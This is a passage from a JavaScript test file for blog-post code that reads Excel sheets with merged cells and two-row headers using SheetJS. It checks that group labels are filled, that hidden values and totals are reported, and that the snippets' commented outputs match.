  // Text in one column: copied down. Also in a value column ("TBD").
  const tbd = run([["North", "Ana", "TBD", ""], ["", "Bo", "", ""]], ["A2:A3", "C2:C3"]);
  assert.deepStrictEqual(tbd.records.map((r) => [r.values.Region, r.values.Amount]), [["North", "TBD"], ["North", "TBD"]]);
  assert.deepStrictEqual(text(tbd.notes), ['A2:A3: "North" copied into A3', 'C2:C3: "TBD" copied into C3']);
  // A number, a date and a boolean in one column: kept in the first row, reported.
  const num = run([["North", "Ana", 100, ""], ["North", "Bo", "", ""]], ["C2:C3"]);
  assert.deepStrictEqual(num.records.map((r) => r.values.Amount), [100, ""]);
  assert.deepStrictEqual(text(num.problems), ["C2:C3: covers 2 rows; 100 is read into C2 only"]);
  const date = run([["North", "Ana", new Date(Date.UTC(2026, 0, 5)), ""], ["North", "Bo", "", ""]], ["C2:C3"]);
  assert.strictEqual(typeof date.records[0].values.Amount, "number"); // a serial number with raw: true
  assert.strictEqual(date.problems.length, 1);
  const bool = run([["North", "Ana", true, ""], ["North", "Bo", "", ""]], ["C2:C3"]);
  assert.deepStrictEqual(text(bool.problems), ["C2:C3: covers 2 rows; true is read into C2 only"]);
  // Text across the whole table: rows skipped with a note. Over two rows: both rows.
  const title = run([["Europe", "", "", ""], ["North", "Ana", 1, ""], ["Total in EUR", "", "", ""], ["", "", "", ""]], ["A2:D2", "A4:D5"]);
  assert.deepStrictEqual(title.records.map((r) => r.row), [3]);
  assert.deepStrictEqual(text(title.notes), ['A2:D2: row 2 skipped: "Europe" spans the table', 'A4:D5: rows 4-5 skipped: "Total in EUR" spans the table']);
  assert.deepStrictEqual(title.problems, []);
  // A number across the whole table: skipped and reported.
  const total = run([["North", "Ana", 1, ""], [500, "", "", ""]], ["A3:D3"]);
  assert.deepStrictEqual([total.records.length, text(total.problems)], [1, ["A3:D3: row 3 skipped: 500 spans the table"]]);
  // Some columns of one row: kept in the first column, reported. An empty merge: left alone.
  const part = run([["North", "Ana", "long note", ""], ["South", "Bo", "", ""]], ["C2:D2", "C3:D3"]);
  assert.deepStrictEqual(text(part.problems), ['C2:D2: covers 2 columns; "long note" is read into C2 only']);
  assert.deepStrictEqual(part.records[0].values, { Region: "North", Rep: "Ana", Amount: "long note", Note: "" });
  // Several rows and columns: reported; the rows are still read.
  const block = run([["North", "", 1, ""], ["", "", 2, ""], ["South", "Cy", 3, ""]], ["A2:B3"]);
  assert.deepStrictEqual(text(block.problems), ['A2:B3: covers 2 rows and 2 columns; "North" is read into A2 only']);
  assert.deepStrictEqual(block.records.map((r) => [r.row, r.values.Region]), [[2, "North"], [3, ""], [4, "South"]]);
  // Starts in the header, ends in the data: reported, unless the rows it reaches are empty.
  const down = run([["", "Ana", 1, ""]], ["A1:A2"]);
  assert.deepStrictEqual(down.records.map((r) => r.values.Rep), ["Ana"]); // records are still returned
  assert.deepStrictEqual(text(down.problems), ["A1:A2: runs from the header into the data; the header may have two rows"]);
  const downEmpty = run([["", "", "", ""], ["North", "Ana", 1, ""]], ["A1:A2"]);
  assert.deepStrictEqual([downEmpty.problems, downEmpty.records.map((r) => r.row)], [[], [3]]);
});
ok("md: hidden values, empty rows and merges outside the table", () => {
  // A value stored under a merge is hidden in Excel: reported and not imported.
  const hidden = readMergedTable(mdBook([["Region", "Rep"], ["North", "Ana"], ["South", "Bo"]], ["A2:A3"]));
  assert.deepStrictEqual(hidden.records.map((r) => r.values.Region), ["North", "North"]);
  assert.deepStrictEqual(text(hidden.problems), ['A2:A3: hides "South" in A3']);
  const across = readMergedTable(mdBook([["Name", "Note", "Amount"], ["Ana", "long note", 5]], ["B2:C2"]));
  assert.deepStrictEqual(text(across.problems), ["B2:C2: hides 5 in C2", 'B2:C2: covers 2 columns; "long note" is read into B2 only']);
  assert.deepStrictEqual(across.records[0].values, { Name: "Ana", Note: "long note", Amount: "" });
  // A row that is empty in the file is skipped, even inside a merge.
  const gap = readMergedTable(mdBook([["Region", "Rep"], ["North", "Ana"], ["", ""], ["", "Bo"]], ["A2:A4"]));
  assert.deepStrictEqual(gap.records.map((r) => [r.row, r.values.Region, r.values.Rep]), [[2, "North", "Ana"], [4, "North", "Bo"]]);
  assert.deepStrictEqual(text(gap.notes), ['A2:A4: "North" copied into A4']);
  // An empty merged cell fills nothing and adds no note.
  const empty = readMergedTable(mdBook([["Region", "Rep"], ["", "Ana"], ["", "Bo"]], ["A2:A3"]));
  assert.deepStrictEqual([empty.notes, empty.problems], [[], []]);
  // A stray comment right of the table does not make a row data or get a label copied in.
  const comment = readMergedTable(mdBook([["Region", "Rep", "", ""], ["North", "Ana", "", ""], ["", "", "", "check"], ["", "Bo", "", ""]], ["A2:A4"]));
  assert.deepStrictEqual(comment.records.map((r) => [r.row, r.values.Region, r.values.Rep]), [[2, "North", "Ana"], [4, "North", "Bo"]]);
  assert.deepStrictEqual(text(comment.notes), ['A2:A4: "North" copied into A4']);
  // A number merged past the last row: the message counts the rows that exist.
  const pastNum = readMergedTable(mdBook([["Rep", "Amount"], ["Ana", 5], ["Bo", ""]], ["B2:B9"]));
  assert.deepStrictEqual(text(pastNum.problems), ["B2:B9: covers 2 rows; 5 is read into B2 only"]);
  // Limits stated in the post: a label alone on its row becomes a record with only that label;
  // in a one-column table a footnote merged down is copied like a label.
  const alone = readMergedTable(mdBook([["Region", "Rep", "Invoice", "Amount"], ["North", "", "", ""], ["", "Ana", "INV-1", 100], ["", "Bo", "INV-2", 90]], ["A2:A4"]));
  assert.deepStrictEqual(alone.records[0], { row: 2, values: { Region: "North", Rep: "", Invoice: "", Amount: "" } });
  assert.strictEqual(alone.records.length, 3);
  const oneCol = readMergedTable(mdBook([["Name"], ["Ana"], ["Note"], [""]], ["A3:A4"]));
  assert.deepStrictEqual(oneCol.records.map((r) => r.values.Name), ["Ana", "Note"]);
  // A merge past the last row fills only the rows that exist.
  const past = readMergedTable(mdBook([["Region", "Rep"], ["West", "Ed"], ["", "Fay"]], ["A2:A9"]));
  assert.deepStrictEqual(text(past.notes), ['A2:A9: "West" copied into A3']);
  // A stray cell right of the table does not widen it; a merge there is ignored.
  const stray = readMergedTable(mdBook([["Name", "Rep", "", ""], ["Ana", "x", "", ""], ["Note", "", "", "?"], ["Bo", "y", "logo", ""]], ["A3:B3", "C4:D5"]));
  assert.deepStrictEqual(text(stray.notes), ['A3:B3: row 3 skipped: "Note" spans the table']);
  assert.deepStrictEqual(stray.problems, []);
  assert.deepStrictEqual(stray.columns, ["Name", "Rep"]);
  // A merge above the header (a title) is ignored when headerTop is set.
  const titled = readMergedTable(mdBook([["Sales export", ""], ["Region", "Rep"], ["North", "Ana"], ["", "Bo"]], ["A1:B1", "A3:A4"]), 1);
  assert.deepStrictEqual(titled.records.map((r) => [r.row, r.values.Region]), [[3, "North"], [4, "North"]]);
  assert.deepStrictEqual(titled.problems, []);
});
ok("md: header checks", () => {
  // A header merged across columns is refused, with no records.
  const q = readMergedTable(mdBook([["Region", "Q1", ""], ["", "Revenue", "Cost"], ["North", 1, 2]], ["B1:C1"]));
  assert.deepStrictEqual([q.records, text(q.problems)], [[], ["B1:C1: header cell merged across columns; this code reads a one-row header only"]]);
  const amount = readMergedTable(mdBook([["Name", "Amount", ""], ["Ana", 1, 2]], ["B1:C1"]));
  assert.strictEqual(amount.problems.length, 1);
  // A title merged across above headerTop is not a header merge.
  const titled = readMergedTable(mdBook([["Sales", "", ""], ["Name", "Rep", "City"], ["Ana", "x", "y"]], ["A1:C1"]), 1);
  assert.deepStrictEqual(titled.problems, []);
  // Repeated names (any case) and data without a name are reported.
  const t = readMergedTable(mdBook([["Name", "name", "", "Email"], ["Ana", "x", "y", "a@b.co"]], []));
  assert.deepStrictEqual(text(t.problems), ["C1: has data but no column name", 'B1: repeats the column name "name"']);
  assert.deepStrictEqual(t.columns, ["Name", "name", "Email"]);
  // A column with neither name nor data is dropped quietly.
  const quiet = readMergedTable(mdBook([["Name", "", "Email"], ["Ana", "", "a@b.co"]], []));
  assert.deepStrictEqual([quiet.problems, Object.keys(quiet.records[0].values)], [[], ["Name", "Email"]]);
  // No names in the header row.
  const none = readMergedTable(mdBook([["", ""], ["Name", "Email"]], []));
  assert.deepStrictEqual(text(none.problems), ["A1: the header row has no column names; if the header is lower, pass its index as headerTop"]);
  // An empty sheet.
  const book = XLSX.utils.book_new();
  XLSX.utils.book_append_sheet(book, XLSX.utils.aoa_to_sheet([]), "S");
  const blank = readMergedTable(XLSX.write(book, { type: "buffer", bookType: "xlsx" }));
  assert.strictEqual(blank.problems.length, 1);
  // A column called __proto__ is an own property, not the prototype.
  const proto = readMergedTable(mdBook([["__proto__", "Name"], ["x", "Ana"]], []));
  assert.strictEqual(Object.getPrototypeOf(proto.records[0].values), Object.prototype);
  assert.strictEqual(Object.getOwnPropertyDescriptor(proto.records[0].values, "__proto__").value, "x");
  // Header names are trimmed.
  assert.deepStrictEqual(readMergedTable(mdBook([[" Name "], ["Ana"]], [])).columns, ["Name"]);
});
ok("md: a sheet that does not start at A1 keeps Excel addresses and row numbers", () => {
  const bytes = mdBook([["Region", "Rep"], ["North", "Ana"], ["", "Bo"], ["Total", ""]], ["B4:B5", "B6:C6"], "B3");
  const { origin, merges } = readXlsx(bytes);
  assert.deepStrictEqual([origin, merges[0]], [{ r: 2, c: 1 }, { address: "B4:B5", top: 1, bottom: 2, left: 0, right: 0 }]);
  const t = readMergedTable(bytes);
  assert.deepStrictEqual(t.records, [{ row: 4, values: { Region: "North", Rep: "Ana" } }, { row: 5, values: { Region: "North", Rep: "Bo" } }]);
  assert.deepStrictEqual(text(t.notes), ['B4:B5: "North" copied into B5', 'B6:C6: row 6 skipped: "Total" spans the table']);
});
ok("md: readXlsx refuses files that are not .xlsx", () => {
  assert.throws(() => readXlsx(new TextEncoder().encode("Region,Rep\nNorth,Ana\n")), TypeError);
  assert.throws(() => readXlsx(new Uint8Array([0xd0, 0xcf, 0x11, 0xe0])), TypeError);
  assert.throws(() => readXlsx(new Uint8Array([])), TypeError);
  // A damaged zip: SheetJS throws.
  assert.throws(() => readXlsx(new Uint8Array([0x50, 0x4b, 3, 4, 0, 0, 0, 0])));
  // An ArrayBuffer works as well as a Uint8Array.
  const u8 = new Uint8Array(ordersBytes);
  assert.deepStrictEqual(readXlsx(u8.buffer.slice(u8.byteOffset, u8.byteOffset + u8.length)).merges.length, 2);
});
ok("md: snippets have no invisible characters", () => {
  for (const s of ["// Orders.xlsx: \"North\" is merged over A2:A4, \"Note: amounts in EUR\" over A6:D6.\nconst sheet = workbook.Sheets[workbook.SheetNames[0]];\nconst records = XLSX.utils.sheet_to_json(sheet, { defval: \"\" });\nrecords.length;          // 5\nrecords[1].Region;       // ''  (Bo's row: \"North\" is stored in A2 only)\nrecords[4].Region;       // 'Note: amounts in EUR'  (the footnote, read as an order)\nsheet[\"!merges\"].length; // 2\n", "// npm install https://cdn.sheetjs.com/xlsx-0.20.3/xlsx-0.20.3.tgz\nimport * as XLSX from \"xlsx\";\n\nconst isEmpty = (value) => String(value ?? \"\").trim() === \"\";\nconst isLabel = (value) => typeof value === \"string\" && value.trim() !== \"\";\n\n// Reads the first sheet of an .xlsx file.\n// rows: one array of cells per row. merges: the merged ranges.\n// Both count from 0 at the first cell of the sheet's stored range (origin).\nfunction readXlsx(bytes) {\n  const data = bytes instanceof ArrayBuffer ? new Uint8Array(bytes) : bytes;\n  // An .xlsx file is a zip archive, and zip archives start with the bytes \"PK\".\n  if (data[0] !== 0x50 || data[1] !== 0x4b) throw new TypeError(\"not an .xlsx file\");\n  const workbook = XLSX.read(data);\n  const sheet = workbook.Sheets[workbook.SheetNames[0]];\n  if (!sheet?.[\"!ref\"]) return { rows: [], merges: [], origin: { r: 0, c: 0 } };\n  const origin = XLSX.utils.decode_range(sheet[\"!ref\"]).s;\n  const rows = XLSX.utils.sheet_to_json(sheet, {\n    header: 1, defval: \"\", blankrows: true, raw: true });\n  const merges = (sheet[\"!merges\"] ?? []).map((m) => ({\n    address: XLSX.utils.encode_range(m), // \"A2:A4\", for messages\n    top: m.s.r - origin.r, bottom: m.e.r - origin.r,\n    left: m.s.c - origin.c, right: m.e.c - origin.c,\n  }));\n  return { rows, merges, origin };\n}\n", "// Fills the merges in the data that are safe to fill; reports the others.\n// Changes rows in place. firstData: index of the first row under the header.\n// width: number of columns in the table.\nfunction fillMerges(rows, merges, firstData, width, origin) {\n  const notes = [];\n  const problems = [];\n  const skipRows = new Set();\n  const excelAddress = (r, c) => XLSX.utils.encode_cell({ r: origin.r + r, c: origin.c + c });\n  // Only the table's columns count: a stray comment further right does not make a row data.\n  const blank = (row) => row.slice(0, width).every(isEmpty);\n  for (const m of merges) {\n    if (m.bottom < firstData) continue; // in or above the header row\n    if (m.top >= rows.length) continue;  // below the last row: nothing to read\n    if (m.left >= width) continue;       // right of the table, such as a logo box\n    if (m.top < firstData) {\n      // A header cell merged down into the data. Harmless only if those rows are empty.\n      const into = rows.slice(firstData, m.bottom + 1);\n      if (!into.every(blank)) {\n        const reason = \"runs from the header into the data; the header may have two rows\";\n        problems.push({ range: m.address, reason });\n      }\n      continue;\n    }\n    const value = rows[m.top][m.left];\n    const last = Math.min(m.bottom, rows.length - 1);\n    // The user sees only the first cell's value. A value stored in another cell of\n    // the range is hidden in Excel, so it is reported and not imported.\n    for (let r = m.top; r <= last; r++) {\n      for (let c = m.left; c <= m.right; c++) {\n        if ((r === m.top && c === m.left) || isEmpty(rows[r][c])) continue;\n        problems.push({ range: m.address, reason: `hides ${JSON.stringify(rows[r][c])} in ${excelAddress(r, c)}` });\n        rows[r][c] = \"\";\n      }\n    }\n    const height = last - m.top + 1; // rows that exist, if the merge runs past the end\n    const span = m.right - m.left + 1;\n    if (span === 1 && isLabel(value)) {\n      // Text in one column over several rows: a group label. Copy it down, except\n      // into rows that are empty in the file (those are skipped, not imported).\n      const filled = [];\n      for (let r = m.top + 1; r <= last; r++) {\n        if (blank(rows[r])) continue;\n        rows[r][m.left] = value;\n        filled.push(excelAddress(r, m.left));\n      }\n      if (filled.length > 0) {\n        notes.push({ range: m.address, reason: `${JSON.stringify(value)} copied into ${filled.join(\", \")}` });\n      }\n    } else if (span === 1) {\n      // A number, date or boolean over several rows, such as one total for two\n      // invoice lines. Copying it would count it twice.\n      if (!isEmpty(value) && last > m.top) {\n        problems.push({ range: m.address, reason: `covers ${height} rows; ${JSON.stringify(value)} is read into ${excelAddress(m.top, m.left)} only` });\n      }\n    } else if (m.left === 0 && m.right >= width - 1) {\n      // One cell across the whole table: a title, a section name or a footnote.\n      for (let r = m.top; r <= last; r++) skipRows.add(r);\n      const first = origin.r + m.top + 1;\n      const where = last > m.top ? `rows ${first}-${origin.r + last + 1}` : `row ${first}`;\n      // Text is skipped quietly; a number across the table (a grand total?) is reported.\n      const list = isLabel(value) || isEmpty(value) ? notes : problems;\n      list.push({ range: m.address, reason: `${where} skipped: ${JSON.stringify(value)} spans the table` });\n    } else if (!isEmpty(value)) {\n      // Several columns but not the whole table: the value belongs to one of them,\n      // and only the user knows which. An empty merge, kept for layout, is left alone.\n      const size = height > 1 ? `${height} rows and ${span} columns` : `${span} columns`;\n      problems.push({ range: m.address, reason: `covers ${size}; ${JSON.stringify(value)} is read into ${excelAddress(m.top, m.left)} only` });\n    }\n  }\n  return { notes, problems, skipRows };\n}\n", "// Reads an .xlsx file with a one-row header into records.\n// headerTop: index of the header row, counted from the first row of the stored\n// range (0 for most files). The header row must not be merged across columns.\nfunction readMergedTable(bytes, headerTop = 0) {\n  const { rows, merges, origin } = readXlsx(bytes);\n  const headerCell = (c) => XLSX.utils.encode_cell({ r: origin.r + headerTop, c: origin.c + c });\n  const columns = (rows[headerTop] ?? []).map((name) => String(name).trim());\n  const width = columns.findLastIndex((name) => name !== \"\") + 1;\n  if (width === 0) {\n    const reason = \"the header row has no column names; if the header is lower, pass its index as headerTop\";\n    return { columns: [], records: [], notes: [], problems: [{ range: headerCell(0), reason }] };\n  }\n  const problems = [];\n  // A header cell merged across columns (\"Q1\" over C1:D1) means a header with two\n  // or more rows. This code reads one header row, so it reports the file instead.\n  for (const m of merges) {\n    if (m.top <= headerTop && m.bottom >= headerTop && m.right > m.left && m.left < width) {\n      problems.push({ range: m.address, reason: \"header cell merged across columns; this code reads a one-row header only\" });\n    }\n  }\n  if (problems.length > 0) return { columns: [], records: [], notes: [], problems };\n\n  const firstData = headerTop + 1;\n  const filled = fillMerges(rows, merges, firstData, width, origin);\n  problems.push(...filled.problems);\n  const isData = (r) => r >= firstData && !filled.skipRows.has(r) &&\n    !rows[r].slice(0, width).every(isEmpty);\n  columns.length = width;\n  columns.forEach((name, c) => {\n    if (name === \"\" && rows.some((row, r) => isData(r) && !isEmpty(row[c]))) {\n      problems.push({ range: headerCell(c), reason: \"has data but no column name\" });\n    }\n  });\n  const seen = new Set();\n  columns.forEach((name, c) => {\n    if (name === \"\") return;\n    // \"Email\" and \"email\" would become one field in most mappings: report it.\n    if (seen.has(name.toLowerCase())) {\n      problems.push({ range: headerCell(c), reason: `repeats the column name ${JSON.stringify(name)}` });\n    }\n    seen.add(name.toLowerCase());\n  });\n\n  const records = [];\n  rows.forEach((row, r) => {\n    if (!isData(r)) return;\n    // Object.fromEntries defines own properties, so a column named \"__proto__\" is safe.\n    // With a repeated name, the later column wins; the problem above says so.\n    const values = Object.fromEntries(\n      columns.flatMap((name, c) => (name ? [[name, row[c] ?? \"\"]] : [])));\n    records.push({ row: origin.r + r + 1, values }); // the row number the user sees in Excel\n  });\n  return { columns: columns.filter((name) => name !== \"\"), records, notes: filled.notes, problems };\n}\n", "let table;\ntry {\n  table = readMergedTable(await file.arrayBuffer());\n} catch (error) {\n  // readXlsx throws a TypeError for a file that is not .xlsx,\n  // and SheetJS throws for a damaged one.\n  // Log the original error, so a bug in your own code is not mistaken for a bad file.\n  console.error(error);\n  const reason = \"the file could not be read as .xlsx\";\n  table = { columns: [], records: [], notes: [], problems: [{ range: null, reason }] };\n}\nconst { columns, records, notes, problems } = table;\n\nrecords.map((r) => `${r.row}: ${r.values.Region}, ${r.values.Rep}`);\n// [ '2: North, Ana', '3: North, Bo', '4: North, Cy', '5: South, Di' ]\nnotes.map((n) => `${n.range}: ${n.reason}`);\n// [ 'A2:A4: \"North\" copied into A3, A4',\n//   'A6:D6: row 6 skipped: \"Note: amounts in EUR\" spans the table' ]\nproblems; // []\n", "// Invoices.xlsx: header Customer, Invoice, Line, Amount (A1:D1). Merged in the data:\n// \"Acme\" over A2:A3, 150 over D2:D3 (one amount for two lines),\n// and \"Paid by card, see note\" over B4:C4.\nproblems.map((p) => `${p.range}: ${p.reason}`);\n// [ 'D2:D3: covers 2 rows; 150 is read into D2 only',\n//   'B4:C4: covers 2 columns; \"Paid by card, see note\" is read into B4 only' ]\nrecords[1].values; // { Customer: 'Acme', Invoice: 'INV-7', Line: 'Shipping', Amount: '' }\n"]) assert(!/[\u00a0\u00ad\u200b-\u200f\u2028\u2029\u202f\u2060\u3000\ufeff]/.test(s));
});
}

// --- blog/read-two-row-excel-header-sheetjs ---
{
const XLSX = require(process.env.XLSX_MODULE || "xlsx");
const fs = require("fs");
const path = require("path");

// Reads a sheet whose header has two rows: group labels such as "Q1" in the
// first row, over the columns they group, and names such as "Revenue" under
// them. Returns { columns, records }, or throws an Error whose `problems`
// list has one line per header cell to fix, starting with its Excel address.
function readTwoRowTable(sheet) {
  const fail = (problems) =>
    Object.assign(new Error(problems.join("\n")), { problems });
  if (!sheet?.["!ref"]) throw fail(["the sheet is empty"]);
  const { s, e } = XLSX.utils.decode_range(sheet["!ref"]);
  const text = (r, c) => {
    const cell = sheet[XLSX.utils.encode_cell({ r, c })];
    return String(cell?.w ?? cell?.v ?? "").replace(/\s+/g, " ").trim();
  };
  const top = [], below = [], problems = [];
  for (let c = s.c; c <= e.c; c++) {
    top[c] = text(s.r, c);
    below[c] = text(s.r + 1, c);
  }

  // A merged cell stores its value in its first cell only: copy it across.
  for (const m of sheet["!merges"] ?? []) {
    const outside = m.e.r < s.r || m.s.r > s.r + 1 || m.e.c < s.c || m.s.c > e.c;
    if (outside) continue; // above the header, in the data, or beside the table
    const where = XLSX.utils.encode_range(m);
    if (m.s.r < s.r) problems.push(`${where}: starts above the header`);
    else if (m.s.r > s.r) problems.push(`${where}: merged in the second header row`);
    else if (m.e.r > s.r + 1) problems.push(`${where}: reaches below the header`);
    else if (m.s.c < s.c || m.e.c > e.c) problems.push(`${where}: crosses the table's edge`);
    else if (m.e.r === s.r && m.s.c <= s.c && m.e.c >= e.c) {
      problems.push(`${where}: spans the whole table; is it a title?`);
    } else {
      for (let c = m.s.c; c <= m.e.c; c++) {
        top[c] = top[m.s.c];
        if (m.e.r === s.r + 1) below[c] = ""; // merged down, like "Region"
      }
    }
  }

  // At least one group label must cover two columns that have names under
  // them. Without one, row 2 is probably data under a one-row header.
  let hasGroup = false;
  for (let c = s.c + 1; c <= e.c; c++) {
    if (top[c] && top[c] === top[c - 1] && below[c] && below[c - 1]) hasGroup = true;
  }
  if (!hasGroup) {
    problems.push(`row ${s.r + 1}: no group label covers two columns; ` +
      "is this a one-row header?");
  }

  const columns = [];
  for (let c = s.c; c <= e.c; c++) {
    const at = XLSX.utils.encode_cell({ r: s.r + 1, c });
    const name = [top[c], below[c]].filter(Boolean).join(" ");
    let hasData = false;
    for (let r = s.r + 2; r <= e.r && !hasData; r++) hasData = text(r, c) !== "";
    const lower = name.toLowerCase();
    if (!name && hasData) {
      problems.push(`${at}: the column has data but no name`);
    } else if (name && !top[c]) {
      problems.push(`${at}: "${name}" has no group label above it`);
    } else if (name && columns.some((n) => n?.toLowerCase() === lower)) {
      problems.push(`${at}: "${name}" is used twice`);
    }
    columns.push(name || null); // null: an empty column, left out of the records
  }
  if (problems.length) throw fail(problems);

  const records = XLSX.utils.sheet_to_json(sheet, {
    header: columns, range: s.r + 2, defval: "" });
  return { columns: columns.filter(Boolean), records };
}

// tests/fixtures/sales-*.xlsx were written by openpyxl 3.1.5 (tools/make_sales_fixture.py).
const salesBook = XLSX.read(fs.readFileSync(path.join(__dirname, "fixtures", "sales-two-row-header.xlsx")));
const sales = salesBook.Sheets[salesBook.SheetNames[0]];
const centeredBook = XLSX.read(fs.readFileSync(path.join(__dirname, "fixtures", "sales-center-across.xlsx")));
const centered = centeredBook.Sheets[centeredBook.SheetNames[0]];
// Writes rows and merges to .xlsx and reads them back, like an uploaded file.
const thSheet = (rows, merges = [], origin) => {
  const sheet = XLSX.utils.aoa_to_sheet(rows, origin ? { origin } : undefined);
  if (origin) sheet["!ref"] = XLSX.utils.encode_range({ s: XLSX.utils.decode_cell(origin), e: XLSX.utils.decode_range(sheet["!ref"]).e });
  sheet["!merges"] = merges.map((a) => XLSX.utils.decode_range(a));
  const book = XLSX.utils.book_new();
  XLSX.utils.book_append_sheet(book, sheet, "S");
  const back = XLSX.read(XLSX.write(book, { type: "buffer", bookType: "xlsx" }));
  return back.Sheets[back.SheetNames[0]];
};
const thError = (sheet) => {
  try { readTwoRowTable(sheet); } catch (e) {
    assert.strictEqual(e.message, e.problems.join("\n"));
    return e.problems;
  }
  throw new Error("expected readTwoRowTable to throw");
};
const show = (v) => typeof v === "string" ? "'" + v + "'" : String(v);

ok("th: SheetJS 0.20.3: the problem lines give what the comments say", () => {
  assert.strictEqual(XLSX.version, "0.20.3");
  const src = "// Sales.xlsx: \"Q1\" is merged over C1:D1, \"Q2\" over E1:F1,\n// \"Region\" over A1:A2 and \"Rep\" over B1:B2.\nconst sheet = workbook.Sheets[workbook.SheetNames[0]];\nconst records = XLSX.utils.sheet_to_json(sheet, { defval: \"\" });\nObject.keys(records[0]).join(\", \"); // 'Region, Rep, Q1, __EMPTY, Q2, __EMPTY_1'\nrecords[0].Q1;                      // 'Revenue'  (header row 2, read as data)\nrecords.length;                     // 4  (three sales rows plus that one)\n";
  const lines = src.split("\n").filter((l) => l && !l.startsWith("//"));
  const setup = lines.filter((l) => l.startsWith("const ")).join("\n");
  let checked = 0;
  for (const line of lines.filter((l) => !l.startsWith("const "))) {
    const m = /^(.*?);\s*\/\/ (.*?)(\s{2,}\(.*\))?$/.exec(line);
    const got = new Function("XLSX", "workbook", setup + "\nreturn (" + m[1] + ");")(XLSX, salesBook);
    assert.strictEqual(show(got), m[2].trim(), line);
    checked++;
  }
  assert.strictEqual(checked, 3);
  // The merges SheetJS reports, and the empty cells they cover.
  assert.deepStrictEqual(sales["!merges"].map((m) => XLSX.utils.encode_range(m)).sort(), ["A1:A2", "B1:B2", "C1:D1", "E1:F1"]);
  for (const a of ["A2", "B2", "D1", "F1"]) assert.strictEqual(sales[a], undefined, a);
});
ok("th: the example gives the output in its comments", () => {
  const { columns, records } = readTwoRowTable(sales);
  const src = "import * as XLSX from \"xlsx\";\nimport { readTwoRowTable } from \"./read-two-row-table.js\";\n\nconst workbook = XLSX.read(await file.arrayBuffer());\nconst sheet = workbook.Sheets[workbook.SheetNames[0]];\ntry {\n  const { columns, records } = readTwoRowTable(sheet);\n  // columns: Region, Rep, Q1 Revenue, Q1 Cost, Q2 Revenue, Q2 Cost\n  // records[1]: { Region: 'North', Rep: 'Bo', 'Q1 Revenue': 90, 'Q1 Cost': 50,\n  //                'Q2 Revenue': 80, 'Q2 Cost': 40 }\n  showPreview(columns, records);\n} catch (error) {\n  showProblems(error.problems ?? [String(error)]); // one line per cell to fix\n}\n";
  assert(src.includes("// columns: " + columns.join(", ") + "\n"));
  const r1 = "{ " + Object.entries(records[1]).map(([k, v]) => (/^\w+$/.test(k) ? k : "'" + k + "'") + ": " + show(v)).join(", ") + " }";
  const shown = src.slice(src.indexOf("// records[1]: ") + 15, src.indexOf("\n  showPreview")).replace(/\n\s*\/\/\s*/g, " ");
  assert.strictEqual(shown, r1);
  assert.strictEqual(records.length, 3);
  assert.deepStrictEqual(records[2], { Region: "South", Rep: "Cy", "Q1 Revenue": 70, "Q1 Cost": 30, "Q2 Revenue": 75, "Q2 Cost": 35 });
  // The example imports the function from the module the post asks you to create.
  assert(src.includes('from "./read-two-row-table.js"'));
  assert("// npm install https://cdn.sheetjs.com/xlsx-0.20.3/xlsx-0.20.3.tgz\nimport * as XLSX from \"xlsx\";\n\n// Reads a sheet whose header has two rows: group labels such as \"Q1\" in the\n// first row, over the columns they group, and names such as \"Revenue\" under\n// them. Returns { columns, records }, or throws an Error whose `problems`\n// list has one line per header cell to fix, starting with its Excel address.\nexport function readTwoRowTable(sheet) {\n  const fail = (problems) =>\n    Object.assign(new Error(problems.join(\"\\n\")), { problems });\n  if (!sheet?.[\"!ref\"]) throw fail([\"the sheet is empty\"]);\n  const { s, e } = XLSX.utils.decode_range(sheet[\"!ref\"]);\n  const text = (r, c) => {\n    const cell = sheet[XLSX.utils.encode_cell({ r, c })];\n    return String(cell?.w ?? cell?.v ?? \"\").replace(/\\s+/g, \" \").trim();\n  };\n  const top = [], below = [], problems = [];\n  for (let c = s.c; c <= e.c; c++) {\n    top[c] = text(s.r, c);\n    below[c] = text(s.r + 1, c);\n  }\n\n  // A merged cell stores its value in its first cell only: copy it across.\n  for (const m of sheet[\"!merges\"] ?? []) {\n    const outside = m.e.r < s.r || m.s.r > s.r + 1 || m.e.c < s.c || m.s.c > e.c;\n    if (outside) continue; // above the header, in the data, or beside the table\n    const where = XLSX.utils.encode_range(m);\n    if (m.s.r < s.r) problems.push(`${where}: starts above the header`);\n    else if (m.s.r > s.r) problems.push(`${where}: merged in the second header row`);\n    else if (m.e.r > s.r + 1) problems.push(`${where}: reaches below the header`);\n    else if (m.s.c < s.c || m.e.c > e.c) problems.push(`${where}: crosses the table's edge`);\n    else if (m.e.r === s.r && m.s.c <= s.c && m.e.c >= e.c) {\n      problems.push(`${where}: spans the whole table; is it a title?`);\n    } else {\n      for (let c = m.s.c; c <= m.e.c; c++) {\n        top[c] = top[m.s.c];\n        if (m.e.r === s.r + 1) below[c] = \"\"; // merged down, like \"Region\"\n      }\n    }\n  }\n\n  // At least one group label must cover two columns that have names under\n  // them. Without one, row 2 is probably data under a one-row header.\n  let hasGroup = false;\n  for (let c = s.c + 1; c <= e.c; c++) {\n    if (top[c] && top[c] === top[c - 1] && below[c] && below[c - 1]) hasGroup = true;\n  }\n  if (!hasGroup) {\n    problems.push(`row ${s.r + 1}: no group label covers two columns; ` +\n      \"is this a one-row header?\");\n  }\n\n  const columns = [];\n  for (let c = s.c; c <= e.c; c++) {\n    const at = XLSX.utils.encode_cell({ r: s.r + 1, c });\n    const name = [top[c], below[c]].filter(Boolean).join(\" \");\n    let hasData = false;\n    for (let r = s.r + 2; r <= e.r && !hasData; r++) hasData = text(r, c) !== \"\";\n    const lower = name.toLowerCase();\n    if (!name && hasData) {\n      problems.push(`${at}: the column has data but no name`);\n    } else if (name && !top[c]) {\n      problems.push(`${at}: \"${name}\" has no group label above it`);\n    } else if (name && columns.some((n) => n?.toLowerCase() === lower)) {\n      problems.push(`${at}: \"${name}\" is used twice`);\n    }\n    columns.push(name || null); // null: an empty column, left out of the records\n  }\n  if (problems.length) throw fail(problems);\n\n  const records = XLSX.utils.sheet_to_json(sheet, {\n    header: columns, range: s.r + 2, defval: \"\" });\n  return { columns: columns.filter(Boolean), records };\n}\n".includes("export function readTwoRowTable"));
});
ok("th: labels centered over columns without a merge are refused as in the post", () => {
  const expected = "// The same report with \"Q1\" and \"Q2\" centered over their columns, not merged.\n// Each label sits in C1 or E1 alone, so readTwoRowTable throws:\nrow 1: no group label covers two columns; is this a one-row header?\nD2: \"Cost\" has no group label above it\nF2: \"Cost\" has no group label above it\n".split("\n").filter((l) => l && !l.startsWith("//"));
  assert.deepStrictEqual(thError(centered), expected);
  assert.strictEqual(centered["!merges"].length, 2); // only Region and Rep are merged
});
ok("th: every refusal in the table", () => {
